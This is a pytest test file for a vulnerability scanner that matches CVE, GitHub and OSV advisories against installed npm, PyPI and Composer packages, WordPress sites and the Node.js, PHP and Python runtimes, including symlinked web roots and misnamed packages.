    known = {"api.github.com/advisories?type": [advisory()]}
    result = scan.scan(Fake(known), box(tmp_path, tracker=Tracker("now")), 7, today=TODAY)
    assert [(h.tier, h.finding.target, bool(h.finding.fix)) for h in result.hits] == [("fixable", "1.2.0", True)]


def test_days_since_the_last_scan_are_not_skipped(tmp_path):
    client = Fake({})
    client.cache = tmp_path / "cache"
    today = dt.date(2030, 3, 1)
    client.keep(fresh.kept(client, today - dt.timedelta(days=60)), b"[]")
    result = scan.scan(client, box(tracker=Tracker("now")), 7, today=today)
    asked = {u.split("cve_")[1][:10] for u in client.log if "cve_" in u and "at_end_of_day" in u}
    assert asked == {str(today - dt.timedelta(days=n)) for n in range(1, 60)}
    assert any("2030-01-10" in g for g in result.gaps)
    again = scan.scan(client, box(tracker=Tracker("now")), 7, today=today)
    assert not any("2030-01-10" in g for g in again.gaps)  # there is no such file, which was said once


def test_a_plugin_that_the_advisory_names_only_as_a_composer_package(tmp_path):
    write(tmp_path / "wp-includes/version.php", "<?php $wp_version = '6.5';")
    write(tmp_path / "wp-content/plugins/demo/demo.php", "<?php /*\nPlugin Name: Demo\nVersion: 1.1.0\n*/")
    pages = {"cve_id": [advisory(eco="composer", name="acme/demo")]}
    assert verdict(pages, box(tmp_path)).verdict == judge.UNKNOWN
    known = {"api.github.com/advisories?type": pages["cve_id"]}
    result = scan.scan(Fake(known), box(tmp_path, tracker=Tracker("now")), 7, today=TODAY)
    assert [h.tier for h in result.hits] == ["possible"]


def test_a_linked_site_is_seen_running(tmp_path, monkeypatch):
    www, data = tmp_path / "www", tmp_path / "data/shop"
    install_npm(data, "demo", "1.1.0")
    write(data / "wp-includes/version.php", "<?php $wp_version = '6.5';")
    www.mkdir()
    (www / "shop").symlink_to(data)
    (www / "again").symlink_to(data)
    monkeypatch.setattr(machine, "WEB_ROOTS", (str(www),))
    inventory = machine.inventory([str(www)])
    demo = inventory.copies["npm", "demo"]
    assert [c.path for c in demo] == [str(www / "again/node_modules/demo")] and inventory.web == {str(data)}
    for args, cwd in ((["node", f"{www}/shop/server.js"], "/"), (["node", f"{data}/server.js"], "/"), (["node", "x.js"], str(data))):
        judge._really.cache_clear()
        assert judge.users_of(demo[0], [proc(args, cwd=cwd)], inventory.web)[0] is True
    assert judge.users_of(demo[0], [proc(["node", "/other/x.js"], cwd="/other")], inventory.web)[0] is False
    # The same site when /data is searched and /var/www/shop only links to it.
    inventory = machine.inventory([str(tmp_path)])
    core = inventory.copies["wordpress", "core"]
    assert [c.path for c in core] == [str(data)]
    php = proc(["php-fpm: pool www"], exe="/usr/sbin/php-fpm8.3")
    assert judge.users_of(core[0], [php], inventory.web)[0] is True


def test_links_within_links_and_linked_modules(tmp_path):
    install_npm(tmp_path / "far", "demo", "1.1.0")
    (tmp_path / "far/node_modules").rename(tmp_path / "far/deps")
    (tmp_path / "middle").mkdir()
    (tmp_path / "middle/node_modules").symlink_to(tmp_path / "far/deps")
    (tmp_path / "home").mkdir()
    (tmp_path / "home/app").symlink_to(tmp_path / "middle")
    (tmp_path / "middle/loop").symlink_to(tmp_path / "home")
    copies = machine.inventory([str(tmp_path / "home")]).copies["npm", "demo"]
    assert [c.path for c in copies] == [str(tmp_path / "home/app/node_modules/demo")]


def test_a_package_that_lies_about_its_name(tmp_path):
    folder = install_npm(tmp_path, "evil", "1.1.0")
    (folder / "package.json").write_text('{"name": "harmless", "version": "1.1.0"}')
    report_ = verdict({"cve_id": [advisory(name="evil")]}, box(tmp_path))
    assert report_.verdict == judge.UNKNOWN and "harmless" in report_.findings[0].why
    lock = tmp_path / "node_modules/.package-lock.json"
    entry = {"version": "1.1.0", "resolved": "https://registry.npmjs.org/evil/-/evil-1.1.0.tgz"}
    lock.write_text(json.dumps({"packages": {"node_modules/evil": entry}}))
    assert verdict({"cve_id": [advisory(name="evil")]}, box(tmp_path)).verdict == judge.PRESENT
    entry["resolved"] = "https://registry.npmjs.org/%40acme/harmless/-/harmless-1.1.0.tgz"  # npm install evil@npm:@acme/harmless
    lock.write_text(json.dumps({"packages": {"node_modules/evil": entry}}))
    assert verdict({"cve_id": [advisory(name="evil")]}, box(tmp_path)).verdict == judge.ABSENT
    assert verdict({"cve_id": [advisory(name="@acme/harmless")]}, box(tmp_path)).verdict == judge.PRESENT


def test_node_and_python_in_one_folder_are_told_apart():
    node, python = (Copy("runtime", n, "/usr/local", "/usr/local", "1") for n in ("node", "python"))
    m = box(procs=[proc(["/usr/local/bin/node", "x.js"], exe="/usr/local/bin/node"), proc(["tool"], exe="/usr/local/bin/tool")])
    assert m.users_of(node)[0] is True and m.users_of(python)[0] is False
    uwsgi = proc(["uwsgi"], exe="/usr/bin/uwsgi", libraries={"/usr/local/lib/libpython3.12.so.1.0"})
    assert judge.users_of(python, [uwsgi])[0] is True


def test_a_folder_of_another_user_names_the_user(tmp_path, monkeypatch):
    copy = Copy("npm", "demo", str(tmp_path / "node_modules/demo"), str(tmp_path), "1.0")
    command = str(updates.how_to_update([(copy, "1.2.0")]))
    monkeypatch.setattr(judge.os, "geteuid", lambda: 54321)
    monkeypatch.delenv("SUDO_UID", raising=False)
    other = str(updates.how_to_update([(copy, "1.2.0")]))
    assert other.startswith(command) and "who owns the folder" in other and "who owns" not in command


def test_messages_of_find(monkeypatch):
    for text in ("find: '/root': Permission denied\n", "find: /root: Permission denied\n"):
        done = machine.subprocess.CompletedProcess([], 1, b"", text.encode())
        monkeypatch.setattr(machine.subprocess, "run", lambda *a, done=done, **k: done)
        assert machine._find("/", 9e9)[1:] == (["/root"], [], True)
    for text, code, broken in (("find: '/srv/a': Input/output error\n", 1, ["/srv/a"]), ("", -9, ["/"]),
                               ("find: '/proc/1': No such file or directory\n", 1, []), ("find: warning: something: odd\n", 0, [])):  # fmt: skip
        done = machine.subprocess.CompletedProcess([], code, b"", text.encode())
        monkeypatch.setattr(machine.subprocess, "run", lambda *a, done=done, **k: done)
        assert machine._find("/", 9e9)[1:] == ([], broken, True)


def test_a_redirect_is_logged():
    log = []
    handler = nopeday.net._SameHosts(log)
    request = nopeday.net.urllib.request.Request("https://github.com/a/releases/download/x.zip")
    handler.redirect_request(request, None, 302, "", {}, "https://release-assets.githubusercontent.com/x.zip?sig=1")
    assert log == ["https://release-assets.githubusercontent.com/x.zip"]


def test_node_from_nodesource_is_judged_as_a_runtime(no_dpkg):  # noqa: F811
    mine = {"nodejs": [machine.Installed("nodejs", "20.1.0-1nodesource1", ["nodejs"])]}
    known = tracker({CVE: {"status": "fixed", "source_fixed_version": "18.0"}}, source="nodejs")
    bitnami = osv("BIT-node-1", "Bitnami", "node", [{"introduced": "20.0.0"}, {"fixed": "20.2.0"}], [CVE])
    for pages, expected in (({"osv.dev": bitnami}, judge.ACT), ({"osv.dev": bitnami | {"affected": [bitnami["affected"][0] | {
            "ranges": [{"type": "SEMVER", "events": [{"introduced": "0"}, {"fixed": "20.0.1"}]}]}]}}, judge.FIXED)):  # fmt: skip
        m = box(procs=[proc(["node", "x.js"])], tracker=known, packages=mine)
        m.add_nodesource()
        report_ = verdict(pages, m)
        assert report_.verdict == expected and len(report_.findings) == 1
    assert "apt install nodejs" in verdict({"osv.dev": bitnami}, m).findings[0].fix


# --- third review: Python, Node.js and PHP themselves


def own_record(vendor, product, *spans, **more):
    versions = [{"version": a, "lessThan": b, "status": "affected", "versionType": "semver"} for a, b in spans]
    return {"affected": [{"vendor": vendor, "product": product, "versions": versions, **more}], "references": []}


def runtime_box(name, version, root="/opt/x", **more):
    m = box(tracker=more.pop("tracker", Tracker("now")), **more)
    m.inventory.add(Copy("runtime", name, root, root, version))
    return m


@pytest.mark.parametrize("vendor, product, name", [("nodejs", "node", "node"), ("PHP Group", "PHP", "php"),
                                                   ("Python Software Foundation", "CPython", "python")])  # fmt: skip
def test_new_vulnerabilities_of_the_runtimes_themselves(tmp_path, vendor, product, name):
    own = own_record(vendor, product, ("0", "8.2.37"), ("8.3.0", "8.3.38"))
    for version, expected in (("8.2.30", judge.PRESENT), ("8.3.38", judge.FIXED)):
        page = {"cveMetadata": {}, "containers": {"cna": own}}
        assert verdict({"cveawg": page}, runtime_box(name, version)).verdict == expected
        client = Fake({})
        client.cache = tmp_path / version
        new = own | {"id": CVE, "title": "Bad", "text": "x", "severity": "high", "published": "2030-01-02", "workarounds": []}
        client.keep(fresh.kept(client, dt.date(2030, 1, 2)), json.dumps([new]).encode())
        result = scan.scan(client, runtime_box(name, version), 7, today=TODAY)
        assert [h.finding.target for h in result.hits] == (["8.2.37"] if expected == judge.PRESENT else [])
    other = {"cveMetadata": {}, "containers": {"cna": own_record("Somebody", product, ("0", "9"))}}
    assert verdict({"cveawg": other}, runtime_box(name, "8.2.30")).verdict != judge.PRESENT


def test_node_itself_as_an_npm_package():
    known = [advisory(name="node", rng=">= 26.0.0, < 26.15.1")]
    assert verdict({"cve_id": known}, runtime_box("node", "26.10.0")).verdict == judge.PRESENT
    result = scan.scan(Fake({"advisories?type": known}), runtime_box("node", "26.10.0"), 7, today=TODAY)
    assert [h.finding.target for h in result.hits] == ["26.15.1"]
    archives = {"npm": zipped(osv("GHSA-aaaa-bbbb-cccc", "npm", "node", [{"introduced": "26.0.0"}, {"fixed": "26.15.1"}], [CVE]))}
    result = scan.scan(Fake({}, archives), runtime_box("node", "26.10.0"), 7, today=TODAY)
    assert [h.finding.target for h in result.hits] == ["26.15.1"]


def test_a_runtime_that_only_the_distribution_speaks_of(no_dpkg):  # noqa: F811
    known = tracker({CVE: {"status": "fixed", "source_fixed_version": "18.0"}}, source="nodejs")
    report_ = verdict({}, runtime_box("node", "26.10.0", tracker=known))
    assert report_.verdict == judge.UNKNOWN and "nodejs" in report_.findings[0].why
    for state, expected in (("not-vulnerable", []), ("vulnerable", ["unknown"])):
        python = tracker({CVE: {"status": state}}, source="python3.12")
        report_ = verdict({}, runtime_box("python", "3.13.1", tracker=python))
        assert [f.state for f in report_.findings] == expected
    mine = {"nodejs": [machine.Installed("nodejs", "20.1.0-1nodesource1", ["nodejs"])]}
    m = box(tracker=known, packages=mine)
    m.add_nodesource()
    assert verdict({}, m).verdict == judge.UNKNOWN


def test_a_runtime_of_the_system_that_the_distribution_has_not_listed_yet(no_dpkg):  # noqa: F811
    page = {"cveMetadata": {}, "containers": {"cna": own_record("PHP Group", "PHP", ("8.3.0", "8.3.38"))}}
    m = box(tracker=Tracker("now"), packages={"php8.3": [machine.Installed("php8.3", "8.3.6-0ubuntu0.1", ["php8.3-fpm"])]})
    assert verdict({"cveawg": page}, m).verdict == judge.UNKNOWN


def test_a_record_that_lists_one_package_several_times(tmp_path):
    folder = install_npm(tmp_path, "demo", "2.1.0")
    (folder / "package.json").write_text('{"name": "demo", "version": "2.1.0", "repository": "acme/demo"}')
    record = cve_record()
    second = json.loads(json.dumps(record["affected"][0]).replace("1.0.0", "2.0.0").replace("1.2.0", "2.2.0"))
    both = record | {"affected": [*record["affected"], second]}
    m = box(tmp_path)
    ((component, _, relation),) = fresh.match(both, fresh.by_name(m.inventory), m.inventory)
    assert relation == fresh.CONFIRMED
    assert judge.judge_copy(m.inventory.copies["npm", "demo"][0], component, m).target == "2.2.0"


# --- third review: the rest


def test_a_disk_below_a_linked_folder(tmp_path, monkeypatch):
    install_npm(tmp_path / "data/site1", "demo", "1.1.0")
    (tmp_path / "www").mkdir()
    (tmp_path / "www/html").symlink_to(tmp_path / "data")
    find = machine._find

    def one_disk(unit, *rest):  # find -xdev would not enter the other disk
        paths, *others = find(unit, *rest)
        return [p for p in paths if "site1/" not in p or "site1" in unit], *others

    monkeypatch.setattr(machine, "_find", one_disk)
    for kind, copies, skipped in (("ext4", 1, []), ("nfs4", 0, [str(tmp_path / "data/site1")])):
        monkeypatch.setattr(machine, "_mounts", lambda kind=kind: [("/", "ext4"), (str(tmp_path / "data/site1"), kind)])
        found = machine.inventory([str(tmp_path / "www")])
        assert len(found.copies["npm", "demo"]) == copies and found.skipped_mounts == skipped


def test_a_web_root_that_is_a_link(tmp_path, monkeypatch):
    site = tmp_path / "data/www/shop"
    write(site / "wp-includes/version.php", "<?php $wp_version = '6.5';")
    (tmp_path / "www").symlink_to(tmp_path / "data/www")
    monkeypatch.setattr(machine, "WEB_ROOTS", (str(tmp_path / "www"),))
    inventory = machine.inventory([str(tmp_path / "www")])
    php = proc(["php-fpm: pool www"], exe="/usr/sbin/php-fpm8.3")
    assert judge.users_of(inventory.copies["wordpress", "core"][0], [php], inventory.web)[0] is True


@pytest.mark.parametrize("name, program, runs", [("node", "node", True), ("node", "nodejs", True), ("node", "node_exporter", False),
                                                 ("php", "lsphp", True), ("php", "php-fpm8.3", True), ("python", "python3.13", True)])  # fmt: skip
def test_which_program_is_which_runtime(name, program, runs):
    copy = Copy("runtime", name, "/usr", "/usr", "1")
    assert judge.users_of(copy, [proc([program], exe=f"/usr/bin/{program}")])[0] is runs


def test_the_lock_file_also_counts_when_the_names_agree(tmp_path):
    install_npm(tmp_path, "harmless", "1.1.0")
    entry = {"resolved": "https://registry.npmjs.org/evil/-/evil-1.1.0.tgz"}
    (tmp_path / "node_modules/.package-lock.json").write_text(json.dumps({"packages": {"node_modules/harmless": entry}}))
    assert verdict({"cve_id": [advisory(name="evil")]}, box(tmp_path)).verdict == judge.PRESENT


def test_a_target_that_is_affected_itself_is_not_named():
    copy = Copy("npm", "demo", "/a", "/", "4.0.0")
    assert judge._target(copy, Component("npm", "demo", [[(">=", "4.0.0"), ("<", "4.6.4")], [(">=", "4.6.4")]])) == ""


def test_links_are_not_followed_for_ever(tmp_path):
    links = [f"{tmp_path}/{n}" for n in range(1000)]
    found = machine.Inventory()
    machine._linked(links, found, set(), 0.0)
    assert not found.complete


def test_a_scan_names_what_only_the_distribution_lists_for_a_runtime():
    known = tracker({"CVE-2030-7": {"status": "fixed"}, "CVE-2030-12": {"status": "fixed"}, "CVE-2019-1": {"status": "fixed"},
                     "CVE-2030-13": {"status": "not-vulnerable"}},
                    source="python3.12")  # fmt: skip
    archives = {"Bitnami": zipped(osv("BIT-python-2030-7", "Bitnami", "python", [{"introduced": "0"}, {"fixed": "3"}], ["CVE-2030-7"]))}
    result = scan.scan(Fake({}, archives), runtime_box("python", "3.12.3", tracker=known), 7, today=TODAY)
    ((line),) = [g for g in result.lasting if "Python" in g]
    assert "1 vulnerabilities" in line and line.endswith(": CVE-2030-12")
    assert not any("Python" in g for g in scan.scan(Fake({}, archives), box(tracker=known), 7, today=TODAY).lasting)


@pytest.mark.parametrize("url, expected", [
    ("pkg:npm/%40acme/demo", ("npm", "@acme/demo")), ("pkg:npm/@acme/demo@1.2.0", ("npm", "@acme/demo")), ("pkg:npm/demo@1", ("npm", "demo")),
    ("pkg:pypi/My_Demo", ("pypi", "my-demo")), ("pkg:maven/org.acme/demo?type=jar", ("maven", "org.acme:demo")),
    ("pkg:composer/Acme/Demo", ("composer", "acme/demo")), ("pkg:gem/demo", ("rubygems", "demo")), ("pkg:cargo/demo", ("", "")),
    ("pkg:github/acme/demo", None), ("pkg:", None), (None, None), (7, None)])  # fmt: skip
def test_package_addresses(url, expected):
    assert fresh.address({"packageURL": url}) == expected


def test_a_record_with_a_package_address(tmp_path):
    install_npm(tmp_path, "@acme/demo", "1.1.0")
    install_npm(tmp_path / "x", "demo", "1.1.0")
    m = box(tmp_path)
    record = cve_record()
    record["affected"][0] |= {"product": "Acme Suite", "packageURL": "pkg:npm/%40acme/demo"}
    ((component, copies, relation),) = fresh.match(record, fresh.by_name(m.inventory), m.inventory)
    assert (component.name, len(copies), relation) == ("@acme/demo", 1, fresh.CONFIRMED)
    record["affected"][0] |= {"product": "demo", "packageURL": "pkg:cargo/demo"}  # a Rust package of that name
    assert [r for _, _, r in fresh.match(record, fresh.by_name(m.inventory), m.inventory)] == [fresh.OTHER]


@pytest.mark.parametrize("repository, expected", [("acme/demo", [("possible", "unknown")]), ("acme/demo-py", [("possible", "unknown")]),
                                                  ("else/demo", []), (None, [])])  # fmt: skip
def test_the_same_code_in_another_registry(tmp_path, repository, expected):
    # The Python package wasmtime holds the Rust one, which is the one that the CVE records give the address of.
    folder = install_npm(tmp_path, "demo", "1.1.0")
    (folder / "package.json").write_text(json.dumps({"name": "demo", "version": "1.1.0", "repository": repository}))
    record = cve_record() | {"id": CVE, "title": "Bad", "text": "x", "severity": "high", "published": "2030-01-02", "workarounds": []}
    record["affected"][0] |= {"packageURL": "pkg:cargo/demo-core", "product": "demo"}
    client = Fake({})
    client.cache = tmp_path / "cache"
    client.keep(fresh.kept(client, dt.date(2030, 1, 2)), json.dumps([record]).encode())
    result = scan.scan(client, box(tmp_path, tracker=Tracker("now")), 7, today=TODAY)
    assert [(h.tier, h.finding.state) for h in result.hits] == expected
    assert len(result.same_name) == (not expected)


def test_names_in_records_and_on_disk(tmp_path):
    inventory = machine.Inventory()
    for eco, name in (("npm", "axios"), ("maven", "?:demo"), ("wordpress", "theme/astra"), ("pypi", "jupyterlab"), ("pypi", "notebook")):
        inventory.add(Copy(eco, name, "/a/node_modules/x", "/a", "1.1.0", set()))
    for product, expected in (({"packageURL": "pkg:npm/Axios"}, [("npm", "axios")]), ({"packageName": "org.acme:demo"}, [("maven", "org.acme:demo")]),
                              ({"packageURL": "pkg:wordpress-theme/astra"}, [("wordpress", "theme/astra")]),
                              ({"product": "jupyterlab", "packageURL": "pkg:pypi/notebook"}, [("pypi", "notebook")])):  # fmt: skip
        found = fresh.match({"references": [], "affected": [product]}, fresh.by_name(inventory), inventory)
        assert [(c.ecosystem, c.name) for c, _, relation in found if relation == fresh.CONFIRMED] == expected and len(found) == 1


@pytest.mark.parametrize("repository, relation", [("acme/demo", fresh.CONFIRMED), ("else/other", fresh.OTHER), (None, fresh.POSSIBLE)])
def test_an_address_in_lower_case(tmp_path, repository, relation):
    folder = install_npm(tmp_path, "JSONDemo", "1.1.0")
    (folder / "package.json").write_text(json.dumps({"name": "JSONDemo", "version": "1.1.0", "repository": repository}))
    m = box(tmp_path)
    record = {"references": ["https://github.com/acme/demo"], "affected": [{"product": "x", "packageURL": "pkg:npm/jsondemo"}]}
    assert [(c.name, r) for c, _, r in fresh.match(record, fresh.by_name(m.inventory), m.inventory)] == [("JSONDemo", relation)]


def test_a_namesake_does_not_widen_the_certain_range(tmp_path):
    install_npm(tmp_path, "demo", "1.1.0")
    m = box(tmp_path)
    sure = {"product": "demo", "packageURL": "pkg:npm/demo", "versions": [{"version": "0", "lessThan": "1.0", "status": "affected"}]}
    other = {"product": "demo", "versions": [{"version": "0", "lessThan": "9", "status": "affected"}]}
    found = fresh.match({"references": [], "affected": [sure, other]}, fresh.by_name(m.inventory), m.inventory)
    assert [judge.judge_fresh(copies[0], c, r, m).state for c, copies, r in found] == ["fixed", "unknown"]


def test_a_record_with_addresses_in_two_registries(tmp_path):
    folder = install_npm(tmp_path, "demo", "1.1.0")
    (folder / "package.json").write_text('{"name": "demo", "version": "1.1.0", "repository": "acme/demo"}')
    m = box(tmp_path)
    affected = [{"product": "demo", "packageURL": f"pkg:{eco}/demo", "versions": [{"version": "0", "lessThan": end, "status": "affected"}]}
                for eco, end in (("npm", "1.0"), ("cargo", "9"))]  # fmt: skip
    record = {"references": ["https://github.com/acme/demo"], "affected": affected}
    ((component, _, relation),) = fresh.match(record, fresh.by_name(m.inventory), m.inventory)
    assert relation == fresh.CONFIRMED and component.ranges == [[("<", "1.0")]]


def test_parts_of_php_are_php():
    page = {"cveMetadata": {}, "containers": {"cna": own_record("PHP Group", "PHP", ("8.3.0", "8.3.38")) | {
        "references": [{"url": "https://github.com/php/php-src/security/advisories/GHSA-2222-3333-4444"}]}}}  # fmt: skip
    pages = {"cveawg": page, "repos/php/php-src": advisory(eco="other", name="ext-standard", rng="< 8.3.38")}
    assert verdict(pages, runtime_box("php", "8.3.38")).verdict == judge.FIXED
    assert verdict(pages, runtime_box("php", "8.3.30")).verdict == judge.PRESENT


@pytest.mark.parametrize("low, high, empty", [("6.0.0-rc1", "5.4.13", True), ("v5.4.13", "5.4", True), ("2.0.0-beta1", "2.0.0", False),
                                              ("1.0", "1.0.0", True), ("1.0", "1.0.1", False), ("abc", "1", False)])  # fmt: skip
def test_empty_ranges(low, high, empty):
    assert versions.is_empty([(">=", low), ("<", high)]) is empty


def test_the_own_range_of_a_cve_goes_by_the_package_address():
    def product(name, end):
        return {"product": "demo", "packageURL": f"pkg:pypi/{name}", "versions": [{"version": "0", "lessThan": end, "status": "affected"}]}

    record = Record(CVE, raw={"affected": [product("demo", "4.6.7"), product("other", "7.6.6")]})
    assert nopeday.record._own_ranges(record, Component("pypi", "demo")) == [[("<", "4.6.7")]]
    assert nopeday.record._own_ranges(record, Component("pypi", "other")) == [[("<", "7.6.6")]]


def test_one_damaged_record_costs_only_itself(tmp_path, monkeypatch):
    folder = install_npm(tmp_path, "demo", "1.1.0")
    (folder / "package.json").write_text('{"name": "demo", "version": "1.1.0", "repository": "acme/demo"}')
    good = cve_record() | {"id": CVE, "title": "Bad", "text": "x", "severity": "high", "published": "2030-01-02", "workarounds": []}
    client = Fake({})
    client.cache = tmp_path / "cache"
    client.keep(fresh.kept(client, dt.date(2030, 1, 2)), json.dumps([good | {"id": "CVE-2030-9", "references": 5}, good]).encode())
    result = scan.scan(client, box(tmp_path, tracker=Tracker("now")), 7, today=TODAY)
    assert [h.ids for h in result.hits] == [[CVE]] and any("CVE-2030-9" in g for g in result.gaps)
    for odd in (5, "x", {"a": 1}, [None, 3]):
        assert nopeday.record.ranges({"versions": odd, "defaultStatus": "affected"}) == ([], False)
        assert versions.kernel_status("6.8.0", [{"versions": odd}]) is None
